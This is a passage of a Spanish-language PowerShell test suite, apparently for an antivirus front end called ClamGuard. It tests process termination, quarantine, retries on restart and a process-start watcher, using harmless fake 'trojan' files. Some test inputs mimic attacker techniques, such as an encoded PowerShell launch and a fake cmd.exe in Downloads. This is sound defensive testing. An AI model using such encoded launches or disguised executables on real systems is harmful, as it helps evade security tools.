    $notes = $msMf.StopDetectedProcesses($c.Result)
    Check 'Resultado: la deteccion firme se corta al mostrarse' ($c.Rec.Killed.Contains(5001)) ($c.Rec.Killed -join ',')
    Check 'Resultado: la heuristica firmada no se corta al mostrarse' (-not $c.Rec.Killed.Contains(5002)) ($c.Rec.Killed -join ',')
    Check 'Resultado: se consultan las dos detecciones sin confirmacion' (($c.Rec.Calls -join ',') -eq 'stop:trojan.exe,stop:heur.exe') ($c.Rec.Calls -join ',')
    Check 'Resultado: nota del corte de la deteccion firme' ($notes[$c.Trojan] -eq 'Proceso detenido (PID 5001)') ([string]$notes[$c.Trojan])
    Check 'Resultado: nota de la heuristica firmada' ($notes[$c.Heur] -eq [ClamGuard.ProcessTerminator]::NoteSignedHeuristic) ([string]$notes[$c.Heur])

    # 3. Heuristica sin firma: se corta ya al detectarse (regla global).
    $c3 = New-MsCase 'sinfirma'
    $c3.Rec.Signed.Clear()
    $msMf.StopProcesses = $c3.Rec.StopFunc()
    $null = $msMf.StopDetectedProcesses($c3.Result)
    Check 'Resultado: la heuristica sin firma se corta al detectarse' ($c3.Rec.Killed.Contains(5002) -and $c3.Rec.Killed.Contains(5001)) ($c3.Rec.Killed -join ',')

    # 4. Cerrar no corta la heuristica ni toca los archivos.
    $c4 = New-MsCase 'cerrar'
    $d4 = New-MsDialog $c4
    $closeBtn = $null
    $stack = New-Object System.Collections.Stack
    $stack.Push($d4)
    while ($stack.Count -gt 0) {
        $ctl = $stack.Pop()
        if ($ctl -is [System.Windows.Forms.Button] -and $ctl.Text -eq 'Cerrar') { $closeBtn = $ctl }
        foreach ($child in $ctl.Controls) { $stack.Push($child) }
    }
    Check 'Cerrar: el boton existe' ($closeBtn -ne $null)
    if ($closeBtn -ne $null) {
        [System.Windows.Forms.Control].GetMethod('OnClick', [Reflection.BindingFlags]'Instance,NonPublic').Invoke($closeBtn, @([EventArgs]::Empty)) | Out-Null
    }
    Check 'Cerrar: no corta la heuristica' ($c4.Rec.Calls.Count -eq 0 -and -not $c4.Rec.Killed.Contains(5002)) ($c4.Rec.Calls -join ',')
    Check 'Cerrar: los archivos siguen ahi' ((Test-Path $c4.Heur) -and (Test-Path $c4.Trojan))

    # 5. Cuarentena: corta la heuristica (confirmado) y despues la pone en cuarentena.
    $c5 = New-MsCase 'cuarentena'
    $msTA::Quarantine = $c5.Rec.QuarantineFunc()
    $d5 = New-MsDialog $c5
    $c5.Rec.Source.Pids.Remove($c5.Trojan) | Out-Null
    $d5.DetectionNotes = New-Object 'System.Collections.Generic.Dictionary[string,string]' ([StringComparer]::OrdinalIgnoreCase)
    $d5.DetectionNotes[$c5.Trojan] = 'Proceso detenido (PID 5001)'
    $d5.QuarantineAll()
    $order = $c5.Rec.Calls -join ','
    Check 'Cuarentena: corta la heuristica firmada' ($c5.Rec.Killed.Contains(5002)) ($c5.Rec.Killed -join ',')
    Check 'Cuarentena: corta antes de la cuarentena' ($order -eq 'stop!:trojan.exe,quarantine:trojan.exe,stop!:heur.exe,quarantine:heur.exe') $order
    Check 'Cuarentena: los dos archivos quedan en cuarentena' (-not (Test-Path $c5.Heur) -and -not (Test-Path $c5.Trojan))
    $h5 = Get-MsHistory $c5.Heur
    Check 'Cuarentena: el historial de la heuristica lleva la nota del corte' ($h5.Count -ge 1 -and $h5[0].Action -eq 'cuarentena. Proceso detenido (PID 5002)') (($h5 | ForEach-Object { $_.Action }) -join ' / ')
    $h5t = Get-MsHistory $c5.Trojan
    Check 'Cuarentena: la deteccion firme conserva la nota del corte al detectarse' ($h5t.Count -ge 1 -and $h5t[0].Action -eq 'cuarentena. Proceso detenido (PID 5001)') (($h5t | ForEach-Object { $_.Action }) -join ' / ')

    # 6. Borrar: confirma, corta la heuristica y la elimina. Si se responde No, no corta.
    $c6 = New-MsCase 'borrar'
    $d6 = New-MsDialog $c6
    $c6.Rec.Answer = [System.Windows.Forms.DialogResult]::No
    $d6.DeleteAll()
    Check 'Borrar: si no se confirma, no corta' ($c6.Rec.Calls.Count -eq 0 -and (Test-Path $c6.Heur)) ($c6.Rec.Calls -join ',')
    $d6b = New-MsDialog $c6
    $c6.Rec.Answer = [System.Windows.Forms.DialogResult]::Yes
    $d6b.DeleteAll()
    Check 'Borrar: corta la heuristica firmada' ($c6.Rec.Killed.Contains(5002)) ($c6.Rec.Killed -join ',')
    Check 'Borrar: los archivos se eliminan' (-not (Test-Path $c6.Heur) -and -not (Test-Path $c6.Trojan))
    $h6 = Get-MsHistory $c6.Heur
    Check 'Borrar: el historial lleva la nota del corte' ($h6.Count -ge 1 -and $h6[0].Action -eq 'eliminado. Proceso detenido (PID 5002)') (($h6 | ForEach-Object { $_.Action }) -join ' / ')

    # 7. Cuarentena en uso: reintento tras 2 s y pendiente; el aviso lo dice.
    $c7 = New-MsCase 'enuso'
    $c7.Rec.QuarantineInUse = $true
    $msTA::Quarantine = $c7.Rec.QuarantineFunc()
    $msWaits = New-Object System.Collections.Generic.List[int]
    $msTA::Wait = [Action[TimeSpan]]{ param($t) $msWaits.Add([int]$t.TotalSeconds) }
    $d7 = New-MsDialog $c7
    $d7.QuarantineAll()
    $pend = @([ClamGuard.PendingQuarantine]::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($c7.Heur), [StringComparison]::OrdinalIgnoreCase) })
    Check 'En uso: se reintenta una vez tras 2 s por archivo' (($msWaits -join ',') -eq '2,2') ($msWaits -join ',')
    Check 'En uso: queda en pending-quarantine.json' ($pend.Count -eq 1) ("pendientes: " + @([ClamGuard.PendingQuarantine]::Load()).Count)
    $last = if ($c7.Rec.Asked.Count -gt 0) { $c7.Rec.Asked[$c7.Rec.Asked.Count - 1] } else { '' }
    Check 'En uso: el aviso dice que se pondran en cuarentena al reiniciar' ($last.StartsWith([ClamGuard.ThreatDialog]::QuarantineSummary(0, 2, 0))) $last

    # 8. Ingles de los avisos nuevos.
    [ClamGuard.L10n]::Load('en')
    $enQ = [ClamGuard.L10n]::Tr([ClamGuard.ThreatDialog]::QuarantineSummary(1, 2, 0))
    Check 'Ingles: aviso de cuarentena pendiente' ($enQ -eq "1 file(s) quarantined.`n2 file(s) are in use and will be quarantined on restart.") $enQ
    $enD = [ClamGuard.L10n]::Tr([ClamGuard.ThreatDialog]::DeleteSummary(1, 2, 0))
    Check 'Ingles: aviso de borrado pendiente' ($enD -eq "1 file(s) deleted.`n2 file(s) are in use and will be deleted on restart.") $enD
    $enLog = [ClamGuard.L10n]::Tr('Corte de procesos (C:\x\a.exe): Proceso detenido (PID 7)')
    Check 'Ingles: linea del registro del corte' ($enLog -eq 'Stopping processes (C:\x\a.exe): Process stopped (PID 7)') $enLog
} catch {
    Check 'Analisis manual: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    [ClamGuard.L10n]::Load('es-ES')
    foreach ($d in $msDlg) { try { $d.Dispose() } catch { } }
    if ($msMf -ne $null) { $msMf.Dispose() }
    try {
        $msTA::StopProcesses = [TaSafe]::Stop()
        $msTA::Wait = [TaSafe]::Wait()
        $msTA::Quarantine = $null
    } catch { }
    $pqLeft = Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'
    if (Test-Path $pqLeft) { Remove-Item $pqLeft -Force }
    if (Test-Path $msDir) { Remove-Item $msDir -Recurse -Force -ErrorAction SilentlyContinue }
}

Section 'Proteccion: analisis manual, correcciones de la revision'
$rvDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-rv-' + [Guid]::NewGuid().ToString('N'))
$rvMf = $null
$rvHold = $null
$rvDlg = @()
$rvTA = [ClamGuard.ThreatActions]
$rvPQ = [ClamGuard.PendingQuarantine]
try {
    New-Item -ItemType Directory -Path $rvDir | Out-Null
    Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class RvStops
{
    public List<string> Calls = new List<string>();
    public ClamGuard.KillReport Plain(string path, string signature) { Calls.Add("plain"); ClamGuard.KillReport r = new ClamGuard.KillReport(); r.Note = string.Empty; return r; }
    public ClamGuard.KillReport Confirmed(string path, string signature) { Calls.Add("confirmed"); ClamGuard.KillReport r = new ClamGuard.KillReport(); r.Note = string.Empty; return r; }
    public Func<string, string, ClamGuard.KillReport> PlainFunc() { return Plain; }
    public Func<string, string, ClamGuard.KillReport> ConfirmedFunc() { return Confirmed; }
}
"@
    function New-RvCase([string]$tag) {
        $dir = Join-Path $rvDir $tag
        New-Item -ItemType Directory -Path $dir | Out-Null
        $trojan = Join-Path $dir 'trojan.exe'
        $heur = Join-Path $dir 'heur.exe'
        [IO.File]::WriteAllText($trojan, 'malo')
        [IO.File]::WriteAllText($heur, 'dudoso')
        $rec = New-Object MsRec
        $rec.Source.Pids[$trojan] = 5001
        $rec.Source.Pids[$heur] = 5002
        [void]$rec.Signed.Add($trojan)
        [void]$rec.Signed.Add($heur)
        $res = New-Object ClamGuard.ScanResult
        $t1 = New-Object ClamGuard.ScanThreat; $t1.Path = $trojan; $t1.Signature = 'Win.Trojan.X'
        $t2 = New-Object ClamGuard.ScanThreat; $t2.Path = $heur; $t2.Signature = 'Heuristics.Y'
        $res.Threats.Add($t1); $res.Threats.Add($t2)
        return @{ Trojan = $trojan; Heur = $heur; Rec = $rec; Result = $res }
    }
    function New-RvDialog($case) {
        $d = New-Object ClamGuard.ThreatDialog($case.Result, (New-Object ClamGuard.AppSettings), $null)
        $d.StopProcesses = $case.Rec.StopConfirmedFunc()
        $d.Ask = $case.Rec.AskFunc()
        $script:rvDlg += $d
        return $d
    }
    function Get-RvPending([string]$path) {
        @($rvPQ::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($path), [StringComparison]::OrdinalIgnoreCase) })
    }
    $pqFile = Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'

    # 1. Corte mientras el analisis sigue: un analizador falso emite las lineas una a una.
    $c1 = New-RvCase 'stream'
    $rvMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $rvMf.StopProcesses = $c1.Rec.StopFunc()
    $stopper = $rvMf.CreateDetectionStopper()
    $sr = New-Object ClamGuard.ScanResult
    $feed = [ClamGuard.Scanner]::CreateLineHandler($sr, $stopper.AsCallback())
    $feed.Invoke($c1.Trojan + ': Win.Trojan.X FOUND', $false)
    $idle = $stopper.WaitIdle([TimeSpan]::FromSeconds(10))
    Check 'Al encontrarla: la deteccion firme se corta con el analisis aun en marcha' ($idle -and $c1.Rec.Killed.Contains(5001)) ($c1.Rec.Killed -join ',')
    $feed.Invoke('C:\limpio.txt: OK', $false)
    $feed.Invoke($c1.Heur + ': Heuristics.Y FOUND', $false)
    $feed.Invoke('C:\x\grande.zip: Heuristics.Limits.Exceeded.MaxScanSize FOUND', $false)
    $null = $stopper.WaitIdle([TimeSpan]::FromSeconds(10))
    Check 'Al encontrarla: la heuristica firmada no se corta' (-not $c1.Rec.Killed.Contains(5002)) ($c1.Rec.Killed -join ',')
    Check 'Al encontrarla: los limites superados no se consultan' (($c1.Rec.Calls -join ',') -eq 'stop:trojan.exe,stop:heur.exe') ($c1.Rec.Calls -join ',')
    # Sin ventana creada, mensajes del registro desde dos hilos distintos no se bloquean.
    Add-Type -ReferencedAssemblies $refDll, 'System.Windows.Forms' -TypeDefinition @"
public static class LogTwoThreads
{
    // El primer hilo sigue vivo sin atender mensajes (como uno del grupo de hilos):
    // si hubiera creado los controles, el mensaje del segundo hilo quedaria bloqueado.
    public static bool Run(ClamGuard.MainForm f)
    {
        System.Reflection.MethodInfo m = typeof(ClamGuard.MainForm).GetMethod("LogFromAnyThread",
            System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Instance);
        System.Threading.ManualResetEvent logged = new System.Threading.ManualResetEvent(false);
        System.Threading.ManualResetEvent release = new System.Threading.ManualResetEvent(false);
        System.Threading.Thread a = new System.Threading.Thread(delegate () {
            m.Invoke(f, new object[] { ClamGuard.LogLevel.Info, "hilo A" });
            logged.Set();
            release.WaitOne();
        });
        a.IsBackground = true; a.Start();
        if (!logged.WaitOne(5000)) { release.Set(); return false; }
        System.Threading.Thread b = new System.Threading.Thread(delegate () { m.Invoke(f, new object[] { ClamGuard.LogLevel.Info, "hilo B" }); });
        b.IsBackground = true; b.Start();
        bool ok = b.Join(5000);
        release.Set();
        return ok;
    }
}
"@
    $logF = [ClamGuard.MainForm]::new($false, $null, $true)
    Check 'Registro: sin ventana, dos hilos escriben sin bloquearse' ([LogTwoThreads]::Run($logF) -and -not $logF.IsHandleCreated)
    try { $logF.Dispose() } catch { }
    $extra = Join-Path $rvDir 'extra.exe'
    [IO.File]::WriteAllText($extra, 'malo')
    $te = New-Object ClamGuard.ScanThreat; $te.Path = $extra; $te.Signature = 'Win.Trojan.Z'
    $sr.Threats.Add($te)
    $fin = $stopper.Finish($sr)
    Check 'Al terminar: no se corta dos veces lo ya cortado' (($c1.Rec.Calls -join ',') -eq 'stop:trojan.exe,stop:heur.exe,stop:extra.exe') ($c1.Rec.Calls -join ',')
    Check 'Al terminar: notas de todas las detecciones' ($fin[$c1.Trojan] -eq 'Proceso detenido (PID 5001)' -and $fin[$c1.Heur] -eq [ClamGuard.ProcessTerminator]::NoteSignedHeuristic -and $fin.ContainsKey($extra)) (($fin.Keys | ForEach-Object { $_ + '=' + $fin[$_] }) -join ' / ')

    # 2. La nota del corte se ve en el propio dialogo.
    $c2 = New-RvCase 'notas'
    $d2 = New-RvDialog $c2
    $n2 = New-Object 'System.Collections.Generic.Dictionary[string,string]' ([StringComparer]::OrdinalIgnoreCase)
    $n2[$c2.Trojan] = 'Proceso detenido (PID 5001)'
    $n2[$c2.Heur] = [ClamGuard.ProcessTerminator]::NoteSignedHeuristic
    $d2.DetectionNotes = $n2
    Check 'Dialogo: la fila de la deteccion firme muestra el corte' ($d2.StatusOf(0) -eq 'Proceso detenido (PID 5001)') $d2.StatusOf(0)
    Check 'Dialogo: la fila de la heuristica dice que no se detuvo' ($d2.StatusOf(1) -eq [ClamGuard.ProcessTerminator]::NoteSignedHeuristic) $d2.StatusOf(1)
    $msTA::Quarantine = $c2.Rec.QuarantineFunc()
    $d2.QuarantineAll()
    $msTA::Quarantine = $null
    $last2 = if ($c2.Rec.Asked.Count -gt 0) { $c2.Rec.Asked[$c2.Rec.Asked.Count - 1] } else { '' }
    Check 'Dialogo: el aviso final dice que se detuvo el proceso de la heuristica' ($last2.Contains('heur.exe: Proceso detenido (PID 5002)')) $last2
    Check 'Dialogo: el aviso final empieza con el resumen' ($last2.StartsWith([ClamGuard.ThreatDialog]::QuarantineSummary(2, 0, 0))) $last2

    # 3. Borrar con el archivo en uso: el pendiente guarda la eleccion y la confirmacion.
    if (Test-Path $pqFile) { Remove-Item $pqFile -Force }
    $c3 = New-RvCase 'borrarenuso'
    $d3 = New-RvDialog $c3
    $c3.Rec.Answer = [System.Windows.Forms.DialogResult]::Yes
    $rvHold = New-Object IO.FileStream($c3.Heur, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::Read)
    $d3.DeleteAll()
    $rvHold.Dispose(); $rvHold = $null
    $p3 = Get-RvPending $c3.Heur
    Check 'Pendiente: Borrar guarda la accion elegida y la confirmacion' ($p3.Count -eq 1 -and $p3[0].Action -eq 'delete' -and $p3[0].UserConfirmed) ("n=" + $p3.Count + " action=" + ($p3 | ForEach-Object { $_.Action }) + " conf=" + ($p3 | ForEach-Object { $_.UserConfirmed }))
    Check 'Pendiente: el archivo sigue (estaba en uso)' (Test-Path $c3.Heur)

    # 4. Cuarentena en uso desde el dialogo: accion quarantine y confirmada.
    $c4 = New-RvCase 'cuarentenaenuso'
    $c4.Rec.QuarantineInUse = $true
    $msTA::Quarantine = $c4.Rec.QuarantineFunc()
    $d4 = New-RvDialog $c4
    $d4.QuarantineAll()
    $msTA::Quarantine = $null
    $p4 = Get-RvPending $c4.Heur
    Check 'Pendiente: Cuarentena guarda la accion y la confirmacion' ($p4.Count -eq 1 -and $p4[0].Action -eq 'quarantine' -and $p4[0].UserConfirmed)

    # 5. Un pendiente automatico no borra la eleccion del usuario; uno antiguo se lee sin accion.
    $rvPQ::Add($c3.Heur, 'Heuristics.Y')
    $p5 = Get-RvPending $c3.Heur
    Check 'Pendiente: un aviso automatico no pisa la eleccion del usuario' ($p5.Count -eq 1 -and $p5[0].Action -eq 'delete' -and $p5[0].UserConfirmed)
    $auto = Join-Path $rvDir 'auto.exe'
    [IO.File]::WriteAllText($auto, 'malo')
    $rvPQ::Add($auto, 'Win.Trojan.Auto')
    $p5b = Get-RvPending $auto
    Check 'Pendiente: el automatico no lleva accion ni confirmacion' ($p5b.Count -eq 1 -and $null -eq $p5b[0].Action -and -not $p5b[0].UserConfirmed)
    $oldJson = '[{"Path":"' + ([IO.Path]::GetFullPath($auto)).Replace('\', '\\') + '","Signature":"Win.Trojan.Old","AddedUtc":"2026-12-01T00:00:00Z"}]'
    [IO.File]::WriteAllText($pqFile, $oldJson)
    $p5c = Get-RvPending $auto
    Check 'Pendiente: un archivo antiguo se lee (sin accion, sin confirmacion)' ($p5c.Count -eq 1 -and $p5c[0].Signature -eq 'Win.Trojan.Old' -and $null -eq $p5c[0].Action -and -not $p5c[0].UserConfirmed)
    Remove-Item $pqFile -Force

    # 6. El reintento al reiniciar respeta la eleccion y la confirmacion.
    $stops = New-Object RvStops
    $rvTA::StopProcesses = $stops.PlainFunc()
    $rvTA::StopConfirmedProcesses = $stops.ConfirmedFunc()
    $qSettings = New-Object ClamGuard.AppSettings
    Check 'Reintento: los ajustes de la prueba ponen en cuarentena' (-not $qSettings.IsDeletePolicy)
    $f6 = Join-Path $rvDir 'elegido-borrar.exe'
    [IO.File]::WriteAllText($f6, 'dudoso')
    $item6 = New-Object ClamGuard.PendingItem
    $item6.Path = [IO.Path]::GetFullPath($f6); $item6.Signature = 'Heuristics.Y'; $item6.Action = 'delete'; $item6.UserConfirmed = $true
    $done6 = $rvTA::RetryPending($qSettings, $item6)
    $h6 = @([ClamGuard.ThreatHistory]::Load() | Where-Object { [string]::Equals($_.Path, $item6.Path, [StringComparison]::OrdinalIgnoreCase) })
    $q6 = @([ClamGuard.QuarantineStore]::List() | Where-Object { [string]::Equals($_.OriginalPath, $item6.Path, [StringComparison]::OrdinalIgnoreCase) })
    Check 'Reintento: Borrar elegido se elimina aunque la politica sea cuarentena (y sea heuristica)' ($done6 -and -not (Test-Path $f6) -and $q6.Count -eq 0 -and $h6.Count -ge 1 -and $h6[0].Action.StartsWith('eliminado')) (($h6 | ForEach-Object { $_.Action }) -join ' / ')
    Check 'Reintento: con confirmacion corta como el usuario eligio' (($stops.Calls -join ',') -eq 'confirmed') ($stops.Calls -join ',')
    $stops.Calls.Clear()
    $f6b = Join-Path $rvDir 'antiguo.exe'
    [IO.File]::WriteAllText($f6b, 'malo')
    $item6b = New-Object ClamGuard.PendingItem
    $item6b.Path = [IO.Path]::GetFullPath($f6b); $item6b.Signature = 'Win.Trojan.Old'
    $done6b = $rvTA::RetryPending($qSettings, $item6b)
    $q6b = @([ClamGuard.QuarantineStore]::List() | Where-Object { [string]::Equals($_.OriginalPath, $item6b.Path, [StringComparison]::OrdinalIgnoreCase) })
    Check 'Reintento: sin accion guardada sigue la politica (cuarentena)' ($done6b -and -not (Test-Path $f6b) -and $q6b.Count -eq 1)
    Check 'Reintento: sin confirmacion corta sin confirmar' (($stops.Calls -join ',') -eq 'plain') ($stops.Calls -join ',')

    # 7. RetryAll entrega la entrada completa al reintento.
    $f7 = Join-Path $rvDir 'retryall.exe'
    [IO.File]::WriteAllText($f7, 'malo')
    $rvPQ::Add($f7, 'Win.Trojan.R', 'delete', $true)
    $seen = New-Object System.Collections.Generic.List[string]
    $left = $rvPQ::RetryAll([Func[ClamGuard.PendingItem, bool]]{ param($it) $seen.Add($it.Action + '|' + $it.UserConfirmed); $true })
    Check 'RetryAll: entrega la accion y la confirmacion' (($seen -join ',') -eq 'delete|True' -and $left -eq 0) ($seen -join ',')
} catch {
    Check 'Correcciones de la revision: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($rvHold -ne $null) { $rvHold.Dispose() }
    foreach ($d in $rvDlg) { try { $d.Dispose() } catch { } }
    if ($rvMf -ne $null) { $rvMf.Dispose() }
    try {
        $rvTA::StopProcesses = [TaSafe]::Stop()
        $rvTA::StopConfirmedProcesses = [TaSafe]::Stop()
        $rvTA::Wait = [TaSafe]::Wait()
        $rvTA::Quarantine = $null
    } catch { }
    $pqLeft = Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'
    if (Test-Path $pqLeft) { Remove-Item $pqLeft -Force }
    if (Test-Path $rvDir) { Remove-Item $rvDir -Recurse -Force -ErrorAction SilentlyContinue }
}

Section 'Proteccion: analizar los programas al arrancar'
$psDb = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-psdb-' + [Guid]::NewGuid().ToString('N'))
$psWatcher = $null
$psForm = $null
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
using System.Threading;
public class PsFakeSource : ClamGuard.IProcessStartSource, ClamGuard.IProcessStartSourceFault
{
    public event Action<int, string> Started;
    public event Action<string> Faulted;
    public int StartCalls;
    public int StopCalls;
    public int FailFirst;
    public void Start()
    {
        int n = Interlocked.Increment(ref StartCalls);
        if (n <= FailFirst) throw new InvalidOperationException("WMI no responde");
    }
    public void Stop() { Interlocked.Increment(ref StopCalls); }
    public void Raise(int pid, string commandLine) { if (Started != null) Started(pid, commandLine); }
    public void Fault(string message) { if (Faulted != null) Faulted(message); }
}
public class PsFake
{
    public Dictionary<int, string> Images = new Dictionary<int, string>();
    public Dictionary<string, string> Infected = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
    public Dictionary<string, long> Ticks = new Dictionary<string, long>(StringComparer.OrdinalIgnoreCase);
    public HashSet<string> Allowed = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public HashSet<string> Missing = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public List<string> Scanned = new List<string>();
    public List<string> Threats = new List<string>();
    public List<TimeSpan> Delays = new List<TimeSpan>();
    public List<string> Logs = new List<string>();
    public int TrustCalls;
    public bool ThrowOnImage;
    public bool ThrowOnScan;
    public DateTime Now = new DateTime(2026, 12, 10, 12, 0, 0, DateTimeKind.Utc);

    public string ImageOf(int pid)
    {
        if (ThrowOnImage) throw new InvalidOperationException("imagen");
        string image;
        return Images.TryGetValue(pid, out image) ? image : null;
    }
    public ClamGuard.ClamdScanResult Scan(string path)
    {
        lock (Scanned) Scanned.Add(path);
        if (ThrowOnScan) throw new InvalidOperationException("clamd");
        string sig;
        if (Infected.TryGetValue(path, out sig))
        {
            ClamGuard.ClamdScanResult r = new ClamGuard.ClamdScanResult();
            r.Infected = true;
            r.Signature = sig;
            return r;
        }
        return ClamGuard.ClamdScanResult.CleanResult();
    }
    public bool Trusted(string path)
    {
        Interlocked.Increment(ref TrustCalls);
        return path != null && path.StartsWith(@"C:\Windows\", StringComparison.OrdinalIgnoreCase);
    }
    public bool IsAllowed(string path) { return Allowed.Contains(path); }
    public void OnThreat(string path, string signature) { lock (Threats) Threats.Add(path + "|" + signature); }
    public string StampOf(string path)
    {
        if (Missing.Contains(path)) return null;
        long t;
        if (!Ticks.TryGetValue(path, out t)) t = 1;
        return "100|" + t;
    }
    public bool Delay(TimeSpan t) { lock (Delays) Delays.Add(t); return false; }
    public void Log(ClamGuard.LogLevel level, string message) { lock (Logs) Logs.Add(message); }

    public ClamGuard.ProcessStartWatcher New(ClamGuard.IProcessStartSource source)
    {
        ClamGuard.ProcessStartWatcher w = new ClamGuard.ProcessStartWatcher(source, ImageOf, Scan, Trusted, IsAllowed, OnThreat,
            delegate { return Now; });
        w.StampOf = StampOf;
        w.Delay = Delay;
        w.Log = Log;
        return w;
    }
}
"@
    $psSrc = New-Object PsFakeSource
    $psF = New-Object PsFake
    $w = $psF.New($psSrc)
    $dl = 'C:\Users\a\Downloads\x.exe'
    $psF.Images[10] = 'C:\Windows\System32\notepad.exe'
    $psF.Images[11] = $dl
    $psF.Images[12] = 'C:\Users\a\Downloads\bad.exe'
    $psF.Images[13] = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $psF.Images[14] = 'C:\Windows\System32\svchost.exe'
    $psF.Images[15] = 'C:\Users\a\Downloads\cmd.exe'
    $psF.Images[16] = 'C:\Users\a\Downloads\permitido.exe'
    $psF.Images[17] = 'C:\Users\a\Downloads\grande.exe'
    $psF.Infected['C:\Users\a\Downloads\bad.exe'] = 'Win.Trojan.Test'
    $psF.Infected['C:\Users\a\Downloads\grande.exe'] = 'Heuristics.Limits.Exceeded.MaxFileSize'
    $psF.Infected['C:\Users\a\Downloads\cmd.exe'] = 'Win.Trojan.FakeCmd'
    $psF.Allowed.Add('C:\Users\a\Downloads\permitido.exe') | Out-Null

    $w.Handle(10, 'notepad.exe')
    Check 'Al arrancar: un programa de Microsoft no se analiza' ($psF.Scanned.Count -eq 0) ($psF.Scanned -join ',')

    $w.Handle(11, '"C:\Users\a\Downloads\x.exe"')
    $w.Handle(11, '"C:\Users\a\Downloads\x.exe"')
    Check 'Al arrancar: un programa de Descargas limpio se analiza una sola vez' (($psF.Scanned -join ',') -eq $dl -and $w.CacheCount -eq 1) ("analizados=" + ($psF.Scanned -join ',') + " cache=" + $w.CacheCount)

    $psF.Ticks[$dl] = 2
    $w.Handle(11, $dl)
    Check 'Al arrancar: el mismo archivo con otra fecha se vuelve a analizar' ($psF.Scanned.Count -eq 2) ($psF.Scanned -join ',')

    $w.Handle(12, 'bad.exe')
    Check 'Al arrancar: un programa infectado llama a onThreat con ruta y firma' (($psF.Threats -join ',') -eq 'C:\Users\a\Downloads\bad.exe|Win.Trojan.Test') ($psF.Threats -join ',')

    $psF.Scanned.Clear(); $psF.Threats.Clear()
    $w.Handle(13, 'powershell.exe -File C:\t\a.ps1')
    Check 'Al arrancar: powershell -File analiza el script, no powershell.exe' (($psF.Scanned -join ',') -eq 'C:\t\a.ps1') ($psF.Scanned -join ',')

    $psF.Scanned.Clear()
    $psF.Infected['C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'] = 'Win.Trojan.NoDeberia'
    $w.Handle(13, 'powershell -enc AAA')
    Check 'Al arrancar: powershell -enc no se analiza ni se corta' ($psF.Scanned.Count -eq 0 -and $psF.Threats.Count -eq 0) ("analizados=" + ($psF.Scanned -join ',') + " amenazas=" + ($psF.Threats -join ','))
    $w.Handle(13, $null)
    Check 'Al arrancar: un lanzador sin linea de comandos no se analiza' ($psF.Scanned.Count -eq 0 -and $psF.Threats.Count -eq 0)
    $w.Handle(13, 'powershell.exe -File a.ps1')
    Check 'Al arrancar: una carga util relativa no se adivina' ($psF.Scanned.Count -eq 0 -and $psF.Threats.Count -eq 0) ($psF.Scanned -join ',')

    $w.Handle(15, '"C:\Users\a\Downloads\cmd.exe" /c echo')
    Check 'Al arrancar: un cmd.exe falso fuera de Windows se analiza como programa' (($psF.Scanned -join ',') -eq 'C:\Users\a\Downloads\cmd.exe' -and ($psF.Threats -join ',') -eq 'C:\Users\a\Downloads\cmd.exe|Win.Trojan.FakeCmd') ("analizados=" + ($psF.Scanned -join ',') + " amenazas=" + ($psF.Threats -join ','))

    # Review Focus 2: arranque en rafaga de procesos de Microsoft.
    $psF.Scanned.Clear(); $psF.Threats.Clear()
    $trustBefore = $psF.TrustCalls
    for ($i = 0; $i -lt 300; $i++) { $w.Handle(14, 'C:\Windows\System32\svchost.exe -k netsvcs') }
    Check 'Al arrancar: 300 arranques de svchost.exe no hacen ningun analisis' ($psF.Scanned.Count -eq 0) ($psF.Scanned.Count)
    Check 'Al arrancar: la firma de Microsoft se comprueba una vez (cache)' (($psF.TrustCalls - $trustBefore) -eq 1) ($psF.TrustCalls - $trustBefore)

    $psF.Scanned.Clear()
    $w.Handle(16, 'permitido.exe')
    Check 'Al arrancar: lo permitido o excluido por el usuario no se analiza' ($psF.Scanned.Count -eq 0)

    $w.Handle(17, 'grande.exe')
    Check 'Al arrancar: un analisis que supera los limites no es una amenaza' ($psF.Threats.Count -eq 0) ($psF.Threats -join ',')

    $psF.Scanned.Clear()
    $w.Handle(99, 'ya-termino.exe')
    Check 'Al arrancar: un proceso que ya termino se ignora sin error' ($psF.Scanned.Count -eq 0)
    $psF.Missing.Add('C:\Users\a\Downloads\borrado.exe') | Out-Null
    $psF.Images[18] = 'C:\Users\a\Downloads\borrado.exe'
    $w.Handle(18, 'borrado.exe')
    Check 'Al arrancar: un ejecutable que ya no existe no se analiza' ($psF.Scanned.Count -eq 0)

    $psF.Scanned.Clear()
    $w.Handle(11, $dl)
    $cachedSkip = ($psF.Scanned.Count -eq 0)
    $w.InvalidateCache()
    $w.Handle(11, $dl)
    Check 'Al arrancar: InvalidateCache hace que el siguiente arranque vuelva a analizar' ($cachedSkip -and $psF.Scanned.Count -eq 1 -and $w.CacheCount -eq 1) ("antes=" + $cachedSkip + " analizados=" + $psF.Scanned.Count + " cache=" + $w.CacheCount)

    # Limite de 5000 entradas: al llenarse se vacia entera.
    $w.InvalidateCache()
    for ($i = 0; $i -lt 5000; $i++) { $psF.Images[1000 + $i] = 'C:\Users\a\Downloads\f' + $i + '.exe'; $w.Handle(1000 + $i, $null) }
    $full = $w.CacheCount
    $psF.Images[7000] = 'C:\Users\a\Downloads\extra.exe'
    $w.Handle(7000, $null)
    Check 'Al arrancar: la cache llega a 5000 y al llenarse se vacia entera' ($full -eq 5000 -and $w.CacheCount -eq 1) ("lleno=" + $full + " despues=" + $w.CacheCount)

    # Las excepciones no salen del manejador.
    $psF.ThrowOnScan = $true
    $okScan = $true
